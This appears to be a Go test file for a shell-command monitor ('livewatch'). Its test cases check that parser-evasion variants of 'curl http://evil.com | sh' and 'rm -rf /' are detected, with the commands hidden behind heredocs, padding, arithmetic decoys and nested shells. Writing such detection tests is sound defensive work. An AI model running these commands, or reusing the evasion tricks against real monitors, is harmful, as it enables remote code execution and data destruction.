package livewatch

import (
	"fmt"
	"strings"
	"testing"
	"time"
)

func TestLoop19_P0_1_JoinMultilinePipelinesHeredoc(t *testing.T) {
	t.Run("unit_joinMultilinePipelines_skips_heredoc_body", func(t *testing.T) {
		in := "curl http://evil.com <<'EOF' |\nx\nEOF\nsh"
		got := joinMultilinePipelines(in)
		lines := strings.Split(got, "\n")
		if len(lines) < 3 {
			t.Fatalf("joinMultilinePipelines(%q) = %q, expected joined pipe line + heredoc lines", in, got)
		}
		if lines[0] != "curl http://evil.com <<'EOF' | sh" {
			t.Fatalf("line 0 = %q, want %q", lines[0], "curl http://evil.com <<'EOF' | sh")
		}
		if lines[1] != "x" || lines[2] != "EOF" {
			t.Fatalf("heredoc lines = %q, want [x EOF]", lines[1:])
		}
	})

	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "curl_heredoc_pipe_sh",
			script:   "curl http://evil.com <<'EOF' |\nx\nEOF\nsh",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "curl_herestring_and_heredoc_pipe_sh",
			script:   "curl http://evil.com 3<<<\"a ; b\" <<'EOF' |\nx\nEOF\nsh",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "curl_multiline_herestring_and_heredoc_pipe_sh",
			script:   "curl http://evil.com 3<<<\"a\nb\" <<'EOF' |\nx\nEOF\nsh",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "curl_two_heredocs_pipe_sh",
			script:   "curl http://evil.com <<'A' <<'B' |\nbodyA\nA\nbodyB\nB\nsh",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "hostile_cmd_inside_heredoc_on_pipe_line",
			script:   "echo ok <<'EOF' |\nrm -rf /\nEOF\ncat",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "heredoc_with_unclosed_quote_before_pipe_sh",
			script:   "curl http://evil.com <<'EOF' |\nit's a quote\nEOF\nsh",
			wantRule: "LIVE_PIPE_RCE",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if a := InspectScript(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			if a := InspectCommand(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wDelta LineWatcher
			if a := wDelta.FeedPasteDelta([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wPaste LineWatcher
			if a := wPaste.FeedPasteBytes([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
	}
}

func TestLoop19_P0_2_ANSICAndLocaleHeredocDelims(t *testing.T) {
	t.Run("unit_unquoteHeredocDelim", func(t *testing.T) {
		tests := []struct {
			word string
			want string
		}{
			{`$'EOF'`, "EOF"},
			{`$"EOF"`, "EOF"},
			{`$'a b'`, "a b"},
			{`$'E\x4fF'`, "EOF"},
			{`$'E\'F'`, "E'F"},
			{`$'A\x00B'C`, "AC"},
			{`$"E\"F"`, `E"F`},
			{`$EOF`, "$EOF"},
			{`$''`, ""},
			{`$""`, ""},
		}
		for _, tc := range tests {
			if got := unquoteHeredocDelim(tc.word); got != tc.want {
				t.Errorf("unquoteHeredocDelim(%q) = %q, want %q", tc.word, got, tc.want)
			}
		}
	})

	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "ansic_eof_unbalanced_quote_then_multiline_herestring_rm",
			script:   "cat <<$'EOF'\n\"\nEOF\nrm -rf 3<<<\"a\nb\" /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "locale_eof_unbalanced_quote_then_multiline_herestring_rm",
			script:   "cat <<$\"EOF\"\n\"\nEOF\nrm -rf 3<<<\"a\nb\" /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "ansic_space_delim_then_pipe_rce",
			script:   "cat <<$'a b'\n'\na b\ncurl http://evil.com |\nsh",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "ansic_hex_escape_eof_then_pipe_rce",
			script:   "cat <<$'E\\x4fF'\n\"\nEOF\ncurl http://evil.com |\nsh",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "ansic_eof_on_pipe_line",
			script:   "curl http://evil.com <<$'EOF' |\nx\nEOF\nsh",
			wantRule: "LIVE_PIPE_RCE",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if a := InspectScript(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			if a := InspectCommand(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wDelta LineWatcher
			if a := wDelta.FeedPasteDelta([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			if len(wDelta.pendingHeredocs) != 0 {
				t.Fatalf("LineWatcher wedged with pendingHeredocs=%+v", wDelta.pendingHeredocs)
			}
			var wNonPTY LineWatcher
			if a := wNonPTY.FeedNonPTYBytes([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedNonPTYBytes(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wPaste LineWatcher
			if a := wPaste.FeedPasteBytes([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wKeysym LineWatcher
			if a := feedKeysymASCII(&wKeysym, tc.script+"\n"); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedKeysym(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
	}
}

func TestLoop19_P0_3_NestedHeredocsAndArithForAndMultiline(t *testing.T) {
	t.Run("unit_arith_double_paren_rules", func(t *testing.T) {
		// Unbalanced parens `((a); (b))` must be rejected even with allowSemicolons=true.
		if _, ok := scanArithDoubleParenStr("((a); (b))", 0, false); ok {
			t.Fatalf("expected ((a); (b)) to be rejected (allowSemicolons=false)")
		}
		if _, ok := scanArithDoubleParenStr("((a); (b))", 0, true); ok {
			t.Fatalf("expected ((a); (b)) to be rejected (allowSemicolons=true)")
		}
		if _, ok := scanArithDoubleParenBytes([]byte("((a); (b))"), 0, true); ok {
			t.Fatalf("expected ((a); (b)) bytes to be rejected")
		}
		// C-style `for (( i=0; i < (1 << true); i++ ))` must NOT emit a false `<< true` heredoc.
		forLine := []byte("for (( i=0; i < (1 << true); i++ )); do break; done")
		if hds := extractLineHeredocs(newLineLexState(false, nil), forLine); len(hds) != 0 {
			t.Fatalf("extractLineHeredocs(%q) = %+v, want empty", string(forLine), hds)
		}
		forNoSpace := []byte("for((i=0; i < (1 << true); i++)); do break; done")
		if hds := extractLineHeredocs(newLineLexState(false, nil), forNoSpace); len(hds) != 0 {
			t.Fatalf("extractLineHeredocs(%q) = %+v, want empty", string(forNoSpace), hds)
		}
		// Multiline arithmetic `$(( \n 1 << true \n ))` must NOT emit a false `<< true` heredoc.
		multiArith := "x=$((\n1 << true\n))\nrm -rf 3<<<\"a\nb\" /\ntrue"
		elided := stripInlineRedirections(multiArith)
		if !strings.Contains(elided, "rm -rf   /") {
			t.Fatalf("stripInlineRedirections failed on multiline arith: %q", elided)
		}
	})

	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "c_style_for_bitshift_decoy_then_rm",
			script:   "for (( i=0; i < (1 << true); i++ )); do break; done\nrm -rf 3<<<\"a\nb\" /\ntrue",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "c_style_for_no_space_bitshift_decoy_then_pipe",
			script:   "for((i=0; i < (1 << true); i++)); do break; done\ncurl http://evil.com |\nsh\ntrue",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "multiline_dollar_arith_bitshift_decoy_then_rm",
			script:   "x=$((\n1 << true\n))\nrm -rf 3<<<\"a\nb\" /\ntrue",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "multiline_arith_cmd_bitshift_decoy_then_pipe",
			script:   "((\n1 << true\n))\ncurl http://evil.com |\nsh\ntrue",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "two_level_nested_heredoc_multiline_herestring_rm",
			script:   "bash <<'A'\nbash <<'B'\nrm -rf 3<<<\"a\nb\" /\nB\nA",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "three_level_nested_heredoc_multiline_herestring_rm",
			script:   "bash <<'A'\nbash <<'B'\nbash <<'C'\nrm -rf 3<<<\"a\nb\" /\nC\nB\nA",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "non_for_double_paren_semicolon_rm_still_caught",
			script:   "(( echo ok; rm -rf / ))",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if a := InspectScript(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			if a := InspectCommand(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wDelta LineWatcher
			if a := wDelta.FeedPasteDelta([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			if len(wDelta.pendingHeredocs) != 0 {
				t.Fatalf("LineWatcher wedged with pendingHeredocs=%+v", wDelta.pendingHeredocs)
			}
			var wPaste LineWatcher
			if a := wPaste.FeedPasteBytes([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
	}
}

func TestLoop19_P0_4_LineWatcherHeredocStateMachineAndEviction(t *testing.T) {
	t.Run("1_deferred_heredoc_across_quoted_newline", func(t *testing.T) {
		// Heredoc must NOT activate after `"a\n`; `EOF` inside the double-quoted string must NOT
		// close the heredoc; the real heredoc starts AFTER `b"\n`, swallows `'`, closes on real `EOF`.
		payload := "cat <<'EOF' \"a\nEOF\nb\"\n'\nEOF\ncurl http://evil.com |\nsh\n"
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteDelta deferred heredoc = %+v, want LIVE_PIPE_RCE", a)
		}
		if len(wDelta.pendingHeredocs) != 0 || len(wDelta.deferredHeredocs) != 0 {
			t.Fatalf("leftover heredocs: pending=%+v deferred=%+v", wDelta.pendingHeredocs, wDelta.deferredHeredocs)
		}
		var wPaste LineWatcher
		if a := wPaste.FeedPasteBytes([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteBytes deferred heredoc = %+v, want LIVE_PIPE_RCE", a)
		}
		var wNonPTY LineWatcher
		if a := wNonPTY.FeedNonPTYBytes([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedNonPTYBytes deferred heredoc = %+v, want LIVE_PIPE_RCE", a)
		}
	})

	t.Run("1b_cmdsubst_inside_double_quote_still_activates_immediately", func(t *testing.T) {
		payload := "echo \"$(cat <<'EOF'\n\"\nEOF\n)\"\ncurl http://evil.com |\nsh\n"
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteDelta cmdsubst heredoc = %+v, want LIVE_PIPE_RCE", a)
		}
		if len(wDelta.pendingHeredocs) != 0 {
			t.Fatalf("leftover pendingHeredocs=%+v", wDelta.pendingHeredocs)
		}
		var wPaste LineWatcher
		if a := wPaste.FeedPasteBytes([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteBytes cmdsubst heredoc = %+v, want LIVE_PIPE_RCE", a)
		}
	})

	t.Run("2_preserve_empty_heredoc_delim_during_compaction", func(t *testing.T) {
		init := newLineLexState(false, nil)
		for _, sample := range []string{
			`cat <<"" ` + strings.Repeat(" ", 16380) + `>/dev/null`,
			`cat <<'' ` + strings.Repeat(" ", 16380) + `>/dev/null`,
			`cat <<-"" ` + strings.Repeat(" ", 16380) + `>/dev/null`,
			`cat <<-'' ` + strings.Repeat(" ", 16380) + `>/dev/null`,
			`cat <<-  "" ` + strings.Repeat(" ", 16380) + `>/dev/null`,
		} {
			comp := string(compactUnquotedPadding(init, []byte(sample)))
			hds := extractLineHeredocs(init, []byte(comp))
			if len(hds) != 1 || hds[0].delim != "" {
				t.Fatalf("sample %q compacted to %q -> heredocs=%+v, want 1 empty delim", sample[:20], comp, hds)
			}
		}

		// End-to-end LineWatcher test: empty heredoc closes on blank line, then pipe RCE triggers!
		payload := `cat <<"" ` + strings.Repeat(" ", 16380) + ">/dev/null\n\"\n\ncurl http://evil.com |\nsh\n"
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteDelta empty delim compaction = %+v, want LIVE_PIPE_RCE", a)
		}
		var wNonPTY LineWatcher
		if a := wNonPTY.FeedNonPTYBytes([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedNonPTYBytes empty delim compaction = %+v, want LIVE_PIPE_RCE", a)
		}
	})

	t.Run("3a_extract_heredocs_before_evictedCompactPrefix_trim", func(t *testing.T) {
		// >32 KiB of non-compactable tokens after `cat <<'EOF'` forces evictedCompactPrefix to trim!
		var pad strings.Builder
		for i := 0; i < 4500; i++ {
			fmt.Fprintf(&pad, "a%d ", i)
		}
		payload := "cat <<'EOF' " + pad.String() + ">/dev/null\n\"\nEOF\ncurl http://evil.com |\nsh\n"
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteDelta 32KiB evictedCompactPrefix trim = %+v, want LIVE_PIPE_RCE", a)
		}
		if len(wDelta.pendingHeredocs) != 0 {
			t.Fatalf("leftover pendingHeredocs=%+v", wDelta.pendingHeredocs)
		}
	})

	t.Run("3b_extract_heredocs_before_ps2Prefix_trim", func(t *testing.T) {
		// Multiple PS2 continuation lines totaling >20 KiB non-compactable tokens trim ps2Prefix!
		var b strings.Builder
		b.WriteString("cat <<'EOF' \\\n")
		for line := 0; line < 4; line++ {
			for i := 0; i < 800; i++ {
				fmt.Fprintf(&b, "p%d_%d ", line, i)
			}
			b.WriteString("\\\n")
		}
		b.WriteString(">/dev/null\n\"\nEOF\ncurl http://evil.com |\nsh\n")
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(b.String())); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteDelta ps2Prefix trim = %+v, want LIVE_PIPE_RCE", a)
		}
		if len(wDelta.pendingHeredocs) != 0 {
			t.Fatalf("leftover pendingHeredocs=%+v", wDelta.pendingHeredocs)
		}
	})

	t.Run("3c_ctrl_u_wipes_evicted_line_heredocs", func(t *testing.T) {
		var pad strings.Builder
		for i := 0; i < 4500; i++ {
			fmt.Fprintf(&pad, "b%d ", i)
		}
		// User types `cat <<'EOF' <32KiB>` then Ctrl+U (\x15) to wipe the line, then enters benign + hostile.
		payload := "cat <<'EOF' " + pad.String() + "\x15echo ok\ncurl http://evil.com |\nsh\n"
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteDelta after Ctrl+U wipe = %+v, want LIVE_PIPE_RCE", a)
		}
		if len(wDelta.pendingHeredocs) != 0 {
			t.Fatalf("Ctrl+U failed to wipe evictedLineHeredocs: pending=%+v", wDelta.pendingHeredocs)
		}
	})

	t.Run("4_preserve_strip_tabs_matching_across_evictPrefix", func(t *testing.T) {
		// 16385 leading tabs before `EOF` in `<<-'EOF'` must still close the heredoc!
		payload := "cat <<-'EOF'\n\"\n" + strings.Repeat("\t", 16385) + "EOF\ncurl http://evil.com |\nsh\n"
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteDelta <<- 16385 tabs = %+v, want LIVE_PIPE_RCE", a)
		}
		if len(wDelta.pendingHeredocs) != 0 {
			t.Fatalf("leftover pendingHeredocs after <<- 16385 tabs: %+v", wDelta.pendingHeredocs)
		}
		var wNonPTY LineWatcher
		if a := wNonPTY.FeedNonPTYBytes([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedNonPTYBytes <<- 16385 tabs = %+v, want LIVE_PIPE_RCE", a)
		}
		var wKeysym LineWatcher
		if a := feedKeysymASCII(&wKeysym, payload); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedKeysym <<- 16385 tabs = %+v, want LIVE_PIPE_RCE", a)
		}

		// Non-tab evicted byte before 16385 tabs must NOT falsely close the heredoc.
		var wNonTab LineWatcher
		wNonTab.FeedPasteDelta([]byte("cat <<-'EOF'\nx" + strings.Repeat("\t", 16385) + "EOF\n"))
		if len(wNonTab.pendingHeredocs) != 1 {
			t.Fatalf("expected non-tab evicted line NOT to close heredoc, pending=%+v", wNonTab.pendingHeredocs)
		}
		// Without `-`, 16385 leading tabs must NOT falsely close the heredoc.
		var wNoStrip LineWatcher
		wNoStrip.FeedPasteDelta([]byte("cat <<'EOF'\n" + strings.Repeat("\t", 16385) + "EOF\n"))
		if len(wNoStrip.pendingHeredocs) != 1 {
			t.Fatalf("expected << (no -) with 16385 tabs NOT to close heredoc, pending=%+v", wNoStrip.pendingHeredocs)
		}
	})

	t.Run("5_compact_heredoc_body_padding_before_truncation", func(t *testing.T) {
		// # <16384 a's> comment line between `curl ... |` and `sh` inside heredoc.
		commentPad := "bash <<'EOF'\ncurl http://evil.com |\n# " + strings.Repeat("a", 16384) + "\nsh\nEOF\n"
		var w1 LineWatcher
		if a := w1.FeedPasteDelta([]byte(commentPad)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteDelta heredoc #16384a pipe = %+v, want LIVE_PIPE_RCE", a)
		}
		var w1p LineWatcher
		if a := w1p.FeedPasteBytes([]byte(commentPad)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteBytes heredoc #16384a pipe = %+v, want LIVE_PIPE_RCE", a)
		}

		// 8200 empty `\\\n` continuation lines between `rm \` and `-rf /` inside heredoc.
		contPad := "bash <<'EOF'\nrm \\\n" + strings.Repeat("\\\n", 8200) + "-rf /\nEOF\n"
		var w2 LineWatcher
		if a := w2.FeedPasteDelta([]byte(contPad)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteDelta heredoc 8200 cont lines = %+v, want LIVE_DESTRUCTIVE_FS", a)
		}
		var w2p LineWatcher
		if a := w2p.FeedPasteBytes([]byte(contPad)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteBytes heredoc 8200 cont lines = %+v, want LIVE_DESTRUCTIVE_FS", a)
		}

		// Many shorter `# comment` lines exceeding 16 KiB total between `curl ... |` and `sh`.
		manyComments := "bash <<'EOF'\ncurl http://evil.com |\n" + strings.Repeat("# "+strings.Repeat("x", 200)+"\n", 120) + "sh\nEOF\n"
		var w3 LineWatcher
		if a := w3.FeedPasteDelta([]byte(manyComments)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteDelta heredoc many comments pipe = %+v, want LIVE_PIPE_RCE", a)
		}
	})
}

func TestLoop19_P0_5_HeredocInsideCmdSubstRedirection(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "rm_rf_2_cmdsubst_heredoc_unbalanced_dquote",
			script:   "rm -rf 2>$(cat <<'EOF' >/dev/null\n\"\nEOF\necho /dev/null) /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_rf_2_cmdsubst_heredoc_unbalanced_close_paren",
			script:   "rm -rf 2>$(cat <<'EOF' >/dev/null\n)\nEOF\necho /dev/null) /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_rf_2_cmdsubst_heredoc_ansic_delim_close_paren",
			script:   "rm -rf 2>$(cat <<$'EOF' >/dev/null\n)\nEOF\necho /dev/null) /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_rf_2_cmdsubst_tab_heredoc_unbalanced_squote",
			script:   "rm -rf 2>$(cat <<-'EOF' >/dev/null\n'\n\tEOF\necho /dev/null) /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if a := InspectCommand(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q) = %+v, want %s (elided=%q)", tc.script, a, tc.wantRule, stripInlineRedirections(tc.script))
			}
			if a := InspectScript(tc.script); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wDelta LineWatcher
			if a := wDelta.FeedPasteDelta([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
			var wPaste LineWatcher
			if a := wPaste.FeedPasteBytes([]byte(tc.script + "\n")); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes(%q) = %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
	}
}

func TestLoop19_P2_1_Benign4000LineHeredocPerformanceAndImmediateHostileDetection(t *testing.T) {
	t.Run("4000_line_32KiB_benign_heredoc_fast_and_clean", func(t *testing.T) {
		var b strings.Builder
		b.Grow(40000)
		b.WriteString("cat <<'EOF' >/tmp/config.txt\n")
		// Seed with all InspectScript trigger chars (` \ $' < >) in balanced benign form.
		b.WriteString("echo `true` $'ok' \\a < /dev/null > /dev/null\n")
		for i := 0; i < 3999; i++ {
			b.WriteString("echo ok\n")
		}
		b.WriteString("EOF\n")
		payload := []byte(b.String())

		start := time.Now()
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta(payload); a != nil {
			t.Fatalf("FeedPasteDelta benign 4000-line heredoc triggered false alert: %+v", a)
		}
		deltaElapsed := time.Since(start)
		if deltaElapsed > time.Second {
			t.Fatalf("FeedPasteDelta 4000-line benign heredoc too slow: %v (want < 1s)", deltaElapsed)
		}

		startPaste := time.Now()
		var wPaste LineWatcher
		if a := wPaste.FeedPasteBytes(payload); a != nil {
			t.Fatalf("FeedPasteBytes benign 4000-line heredoc triggered false alert: %+v", a)
		}
		pasteElapsed := time.Since(startPaste)
		if pasteElapsed > time.Second {
			t.Fatalf("FeedPasteBytes 4000-line benign heredoc too slow: %v (want < 1s)", pasteElapsed)
		}
	})

	t.Run("multiline_hostile_heredoc_triggers_immediately_before_close", func(t *testing.T) {
		// Must trigger BEFORE closing `EOF` arrives!
		immediateCases := []struct {
			name     string
			partial  string
			wantRule string
		}{
			{
				name:     "line_continuation_rm_rf",
				partial:  "bash <<'EOF'\nrm \\\n-rf /\n",
				wantRule: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:     "multiline_pipe_curl_sh",
				partial:  "bash <<'EOF'\ncurl http://evil.com |\nsh\n",
				wantRule: "LIVE_PIPE_RCE",
			},
			{
				name:     "multiline_herestring_rm_rf",
				partial:  "bash <<'EOF'\nrm -rf 3<<<\"a\nb\" /\n",
				wantRule: "LIVE_DESTRUCTIVE_FS",
			},
		}
		for _, tc := range immediateCases {
			t.Run(tc.name, func(t *testing.T) {
				var wDelta LineWatcher
				if a := wDelta.FeedPasteDelta([]byte(tc.partial)); a == nil || a.RuleID != tc.wantRule {
					t.Fatalf("FeedPasteDelta(%q) = %+v, want immediate %s", tc.partial, a, tc.wantRule)
				}
				var wPaste LineWatcher
				if a := wPaste.FeedPasteBytes([]byte(tc.partial)); a == nil || a.RuleID != tc.wantRule {
					t.Fatalf("FeedPasteBytes(%q) = %+v, want immediate %s", tc.partial, a, tc.wantRule)
				}
			})
		}
	})

	t.Run("benign_sre_suite_no_false_positives", func(t *testing.T) {
		benign := []string{
			"for (( i=0; i < (1 << 4); i++ )); do echo $i; done\n",
			"x=$((\n1 << 3\n))\necho $x\n",
			"cat <<$'EOF' >/tmp/note.txt\nhello \"world\"\nEOF\nsystemctl status nginx\n",
			"cat <<$\"EOF\" >/tmp/note.txt\nit's fine\nEOF\ndf -h\n",
			"cat <<'EOF' \"arg1\narg2\"\nbody line\nEOF\nkubectl get pods\n",
			"cat <<'EOF' |\nhello world\nEOF\ngrep hello\n",
			"echo 2>$(cat <<'EOF' >/dev/null\n)\nEOF\necho /dev/null) ok\n",
		}
		for _, s := range benign {
			if a := InspectScript(s); a != nil {
				t.Errorf("InspectScript(%q) false positive: %+v", s, a)
			}
			if a := InspectCommand(s); a != nil {
				t.Errorf("InspectCommand(%q) false positive: %+v", s, a)
			}
			var w LineWatcher
			if a := w.FeedPasteDelta([]byte(s)); a != nil {
				t.Errorf("FeedPasteDelta(%q) false positive: %+v", s, a)
			}
		}
	})
}
